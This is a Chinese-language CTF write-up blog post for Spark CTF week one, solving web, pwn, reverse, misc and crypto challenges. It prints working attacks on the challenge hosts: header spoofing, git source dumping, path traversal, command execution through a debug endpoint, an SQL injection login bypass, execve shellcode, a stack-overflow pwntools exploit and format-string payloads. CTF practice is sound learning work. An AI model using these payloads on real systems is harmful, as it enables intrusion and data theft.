---
title: "Week 1 · Web / Pwn / Reverse / Misc / Crypto"
date: "2026-10-04 11:49:36"
categories:
  - Spark CTF
tags:
  - CTF
  - Writeup
description: "Web 5 题 · Pwn 5 题 · Reverse 4 题 · Misc 6 题 · Crypto 4 题，含环境入门与格式化字符串。"
cover: "/img/cover/week1.svg"
---

## Web

### FLAG 怪盗团·一
1. 试炼01
   题目需要我们向 /api/challenge/handshake 发送 POST 请求，请求正文包含 codename=JOKER，可用curl发送请求。

   ```bash
   curl.exe -X POST -d "codename=JOKER" 0.0.0.0/api/challenge/handshake
   ```
2. 试炼02
   请求 /api/challenge/trust，伪造用于标识客户端的真实 IP 地址的请求头为本地回环地址。

   ```bash
   curl.exe -H "X-Forwarded-For:0.0.0.0" 0.0.0.0/api/challenge/trust
   ```
3. 试炼03
   请求 /api/challenge/trust，添加表示代理服务器的请求头，内容为 phantom-proxy

   ```bash
   curl.exe -H "Via: phantom-proxy" 0.0.0.0/api/challenge/trust
   ```
4. 试炼04
   请求 /api/challenge/trust，添加表示当前请求页面的来源页面的地址的请求头，内容为 https://mementos.local/。

   ```bash
   curl.exe -H "Referer: https://mementos.local/" 0.0.0.0/api/challenge/trust
   ```
5. 获取目标网站的源码
   用git-dumper获取

   ```bash
   git-dumper http://0.0.0.0/medjed/.git/ ./source
   ```
6. 从source文件中找flag，直接查找未找到，进一步检查历史修改记录。

   ```
   git log -p
   ```
   得到flag
   ![alt text](/spark-ctf/images/image.png)

### 太棒了，我逐渐理解一切
1. 查找线索
   游戏本身通关难度较大，因此不考虑非预期解。在源代码中查找//，发现注释中存在提示
   ![alt text](/spark-ctf/images/image-1.png)
   也就是说，我们需要发送数据给服务器来获取flag
2. 检查代码
   发现api接口/api/game/check，每次游戏状态更新都会用此来更新。代码中给出了hp需要大于0，但从changestate函数中能看出需要发送hp和san两个数据。
3. 发送请求
   发送hp=100，san取各种各样的值，最后发现san为0即可。

   ```bash
   curl.exe -X POST -H "Content-Type: application/json" -d "{\"hp\":100,\"san\":0}" http://0.0.0.0/api/game/check
   ```
   ![alt text](/spark-ctf/images/image-3.png)
   这就是答案。

### 小雷的 vibe coding 之旅 (1)
1. 先看源代码
   元素中藏着出题人的提示（一看就没少刷豆包猎奇视频）
   ![alt text](/spark-ctf/images/image-4.png)
   那么直接访问后台
2. 弱口令爆破
   源代码提示密码十分简单，运行弱口令爆破脚本找到密码为admin123（账号已经猜测为admin），进入后台。
3. 路径穿越漏洞利用
   这里只有假flag，从首页提示下载漏洞以及‘后端代码里好像还有一个谁都没见过的神秘页面’提示可以知道要下载源代码。
   测试http://0.0.0.0/xiaolei-adminbackend/download?file=../app.py ,成功，获取到了源代码（怎么都是flask）
4. 任意命令执行
   源代码里面发现路由/xiaolei-adminbackend/xiaolei-debug未鉴权且没有过滤命令，于是发送

   ```bash
   curl -X POST -H 'Content-Type: application/json' -d '{"cmd":"find / -iname \"*flag*\" -not -path \"/proc/*\" -not -path \"/sys/*\""}' http://0.0.0.0/xiaolei-adminbackend/xiaolei-debug
   ```
   返回{"cmd":"find / -iname \"*flag*\" -not -path \"/proc/*\" -not -path \"/sys/*\"","output":"/flag_608acb1e\n/app/files/flag.txt\n"}
   读取真flag

   ```bash
   curl -X POST -H 'Content-Type: application/json' -d '{"cmd":"cat /flag_608acb1e"}' http://0.0.0.0/xiaolei-adminbackend/xiaolei-debug
   ```
   返回{"cmd":"cat /flag_608acb1e","output":"flag{REDACTED}\n"}
   获得flag

### 还有谁想当管理员
1. 寻找线索
   题目提示要看源代码，很容易就能从源代码中找到SQL语句
   ![](/spark-ctf/images/2026-10-04-20-08-07.png)
2. SQL漏洞
   这道题并未涉及到复杂的sql注入，由图得知其为单引号闭合，填入**admin='OR 1=1 -- ,password=123**即可通过，获取flag
   ![](/spark-ctf/images/2026-10-04-20-11-51.png)

### 废弃的网站
1. 观察页面
   有提示**学安全的朋友和我说我这网站有什么"机器人"？不管了应该没什么大问题吧。**，暗示网页存在/robots.txt，直接访问。
   ![](/spark-ctf/images/2026-10-04-20-15-00.png)
2. 隐藏路径访问
   进入./legacy-note.txt，提示有**Temporary path:/old-admin/login.php**
   直接访问。
3. md5验证
   注意到
   ![](/spark-ctf/images/2026-10-04-20-19-04.png)
   只ban掉了一个魔法字符串，那直接用其他的即可，如240610708，因此传参**token=240610708**.
4. 变量覆盖
   ![](/spark-ctf/images/2026-10-04-20-23-55.png)
   显然可以覆盖参数role，传入**profile[role]=archivist**
5. 输入归档密钥
   无他，根据下面要求输入即可
   ![](/spark-ctf/images/2026-10-04-20-32-17.png)
   传入**key=ARCHI012abcd**
   ![](/spark-ctf/images/2026-10-04-20-37-24.png)
   我过关！

## Pwn

### level up？
1. 分辨文件

   ```bash
   file ./level_up
   ```
   得到这是ELF 64-bit LSB executable文件，直接运行，输入8即可获取shell
2. nc连接
   连接上地址后，输入8，即可获取flag
   ![](/spark-ctf/images/2026-10-05-00-25-22.png)

### 哪边是好的
1. IDA反编译
   ![](/spark-ctf/images/2026-10-05-00-29-28.png)
   接下来按要求行事（）（注意good和bad的值在rodata中）
2. 构造payload

   ```Python 
   from pwn import *

   p = remote('0.0.0.0',31821)

   p.recvuntil(b'Input: ')
   p.send(b'ILovePwn')
   p.recvuntil(b'Input: ')
   p.sendline(b'ILovePwn')
   p.recvuntil(b'Input: ')
   p.sendline(b'1131796') # 114514
   p.recvuntil(b'[y/N]? ')
   p.send(b'y')
   p.recvuntil(b'Input: ')
   p.send(p32(0x1919810)) # 1919810
   p.recvuntil(b'Input: ')
   p.send(b'ILovePwn')
   p.recvuntil(b'Input: ')
   p.send(b'ILovePwn\x00X')
   p.recvuntil(b'Input: ')
   p.sendline(b'ILovePwn')

   p.interactive()
   ```
   运行，得到结果
   ![](/spark-ctf/images/2026-10-05-01-06-18.png)

### Abyss Shellcode
1. IDA反编译
   ![](/spark-ctf/images/2026-10-05-01-33-19.png)
   从代码中可以看出程序申请了一块空间用来存放输入并执行，存在任意指令执行漏洞，所以丢机器码给它
2. 编写脚本

   ```Python
   from pwn import *

   shellcode = b'\x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x56\x53\x54\x5f\x6a\x3b\x58\x99\x0f\x05' #问AI的（汗流浃背）
   p = remote('0.0.0.0',45974)

   p.recvuntil(b'Give me your shellcode:')
   p.send(shellcode)   

   p.interactive()
   ```
3. 发送请求
   运行，得到结果
   ![](/spark-ctf/images/2026-10-05-01-51-14.png)

### Heavensdoor
1. IDA反编译
   ![](/spark-ctf/images/2026-10-06-00-50-20.png)
   显然存在栈溢出漏洞，v4只存40字节的玩意，read却能塞上256字节，所以只要构造payload，使得溢出覆盖函数返回地址，恰好返回到'bin/sh/'这里就可以获得shell
2. 构造payload

   ```Python
   from pwn import *

   p = remote('0.0.0.0',46231)
   RET_GADGET = 0x401184   
   HEAVENS_DOOR = 0x401240 
   OFFSET = 0x28

   p.recvuntil(b'Now, knock.')
   payload = b'A' * OFFSET + p64(RET_GADGET) + p64(HEAVENS_DOOR)
   p.sendline(payload)
   p.recvuntil(b'Come in.')
   p.interactive()
   ```
   这里的HEAVENS_DOOR和RET_GADGET都可以在ida中找到（或者用pwn模块或其他工具）
3. 发送请求
   ![](/spark-ctf/images/2026-10-06-22-52-51.png)
   得到flag

### 格式化打印机
1. 第一关
   没什么好说的，%lx.复制8次探测出所有结果，然后```%7$lx```
2. 第二关

   ```
   %7$012lx.%6$012lx
   ```
3. 第三关

   ```
   %3$lx.%8$lx.%8$lx.%5$08lx.%%
   ```
   ![](/spark-ctf/images/2026-10-07-19-39-13.png)

## Reverse

### 提瓦特委托局·一：欢迎来到逆向世界
1. IDA反编译
   ![](/spark-ctf/images/2026-10-07-20-08-32.png)
   提示已经写到脸上了（不过不知道是不是bug，f被ida吞掉了）
2. 拼起来
   string，export，section的合在一起，就是flag{REDACTED}（搞了半天还要我自己补上flag和感叹号）

### 曼波维修部·一：你先别急，让它跑一下
1. IDA反编译
   啥reverse题目，一堆解密，怀念pwn了...
   ![](/spark-ctf/images/2026-10-07-20-28-03.png)
   这里就是加密逻辑，一大堆移位异或啥的
2. 代码解密

   ```Python
   MASK32 = 0xffffffff
   T1 = bytes.fromhex("1729436183a7c1e3357219b45d90ee086a2cf1479bd0547e1188cd3fa2650bda")
   T2 = bytes.fromhex("52317718d2449a0fbc2663e805914ad739af106cf5822dc0741b9856e103bd49")
   TARGET = bytes.fromhex("c11e8d132002be072802cddcd78538279c800132734290f5")

   state = 0xc0ffee11
   for i in range(32):
    state = ((state ^ ((T1[i] << ((i & 3) * 8)) & MASK32)) + T2[31 - i] - 0x61c88647) & MASK32

   key = bytearray(24)
   for j in range(24):
    state = ((state ^ (state << 13)) ^ (state >> 17) ^ (state << 5)) & MASK32
    idx = (11 * j ^ state) & 0x1f
    b = (state >> ((j & 3) * 8)) & 0xff
    key[j] = (b ^ T1[idx] ^ T2[(idx + j + 7) & 0x1f] ^ ((61 * j) & 0xff)) & 0xff

   rot = [TARGET[(j + 5) % 24] for j in range(24)]
   plain = [(((r >> 1) | ((r << 7) & 0xff)) & 0xff) ^ key[i] for i, r in enumerate(rot)]
   print(b"flag{REDACTED}")
   ```
   借助了一些世界之外的力量写代码，里面的t1，t2啥的都可以在IDA中的data找到，算是直接给了密钥了。
3. 获取flag
   解出来就是
   **flag{REDACTED}**

### 银河售后中心·一：垃圾桶也要验证码？
1. 反编译
   使用jadx反编译
   ![](/spark-ctf/images/2026-10-08-16-46-08.png)
   里面只有两个activity，看verifier那个就是加解密逻辑
2. 解码
   check()里面就是加密逻辑，相关密钥从mask和order那里都能找到，写代码解密即可。经过移位和异或就能得到
   **flag{REDACTED}**

### 阿萨拉下班指南·一：机密档案
1. upx解壳
   die检测到是加了upx的壳，那么用upx的官方工具解壳就行
2. 反编译
   ![](/spark-ctf/images/2026-10-08-17-01-53.png)
   进入里面的函数可以看到与上文同样复杂的加密。。。总之从rdada中提取出加密后的密码后反向解密就可以了，可以用这个公式inp[(3+5k) mod 24] = (box[k] - k) XOR table[k mod 6]
   解出来为**flag{REDACTED}**

## Misc

### MISSION 01 「为了世界和平，组建家庭吧」
1. 题目提示
   题目都说了四个通道，那就是LSB隐写咯，还要找4个碎片。

   ```bash
   zsteg -a /mnt/c/Users/counter/Downloads/photo.png
   ```
   获取两个碎片PHOtO_hiDES_53cre7s_和cOlOr_P1ANe5}
2. 精准查询
   ![](/spark-ctf/images/2026-10-07-21-00-00.png)
   (请输入文本，藏得这么严实)
   获得in_@l1_
3. 找最后一个
   输指令已经找不到了，一时兴起去了网站https://www.georgeom.net/StegOnline/image
   获得
   ![](/spark-ctf/images/2026-10-07-21-03-33.png)
   至此找齐，拼接就是。

### MISSION 02 「被搅乱的入学证件照」
1. 阿诺德猫脸变换
   题目明示阿诺德猫脸变换，Exif找到信息777，但不知道怎么用
2. 直接爆破
   用脚本在a=-5到5，b=-5到5，t=1到10这个范围内生成图片，再选取最不像原来置乱的图片再次进行上述操作，3次之后即可出结果（爆破太烦了我就不贴图片了，顺带一提，这种解法比较难复原到原图，不过看出flag足够了）

### AEGIS-TRACE
1. base32解码
   找到异常长的文本后，注意到有base32编码的提示，那么就base32解码，解码结果不贴了
2. base91解码
   统计字符数，发现有91种，刚好cyberchef有base92解码，直接解了
   ![](/spark-ctf/images/2026-10-07-21-15-45.png)
3. base58解码
   理由同上，解码出来长这样
   ![](/spark-ctf/images/2026-10-07-21-20-06.png)
   有个iVBOR，懂你意思
4. from base64 to image
   ![](/spark-ctf/images/2026-10-07-21-22-50.png)
   得到flag

### FLAG 怪盗团·番外
1. 获取代码
   ![](/spark-ctf/images/2026-10-08-12-39-36.png)
   这道题本质上就是一道签到题，直接把brainfuck代码丢给AI即可
2. 解码
   ![](/spark-ctf/images/2026-10-08-12-41-00.png)
   （自制工具箱，v我50给你）

### OSINT之旅1
1. 读取图片
   图片上栅栏有小字，模糊搜索就可以知道是kitemaniak，用这个继续搜索，发现官网
2. 活动地点
   官网上写着trasimeno，搜索就可以知道这就是那个湖，再用经纬度搜索系统搜一下就知道了
3. 拼接flag
   谁设计的要用lago，我用lake半年都不通过。。。不过最后还是过了

### 惊鸿一瞥
1. 爆破密码
   很好的奶娃，使我心生爱慕

   ```bash
   stegcracker ./challenge_qingshu.jpg /mnt/e/CTF/rockyou.txt
   ```
   ![](/spark-ctf/images/2026-10-08-12-51-36.png)
2. 分辨文件
   发现是zip，修改后缀为zip后解压，出来flag，base64解码后拿到flag
   ![](/spark-ctf/images/2026-10-08-12-55-45.png)

## Crypto

### Crypto环境入门小指南
1. 装环境拿flag
   装好sage直接运行给的文件就行

### PRNG_1
1. 分析文件
   这是一个标准的线性同余生成器，只需要从它生成的第一个结果逆推即可
2. 利用公式
   inv_a = pow(a, -1, n)
   x = output[-1]
   for _ in range(5):
    x = ((x - b) * inv_a) % n
   得到**flag{REDACTED}**

### Bitwise_shuffle
1. 分析
   这道题就纯粹考运算顺序和位运算，一步一步算回去就行
   得到**flag{REDACTED}**

### RSA_1
1. 分析文件
   这是一道RSA机密题，分成了两个stage，stage1可以直接解出来，stage2则是通过数学推导，运用逆元性质解出来（题目保证了同余）
   得到**flag{REDACTED}**
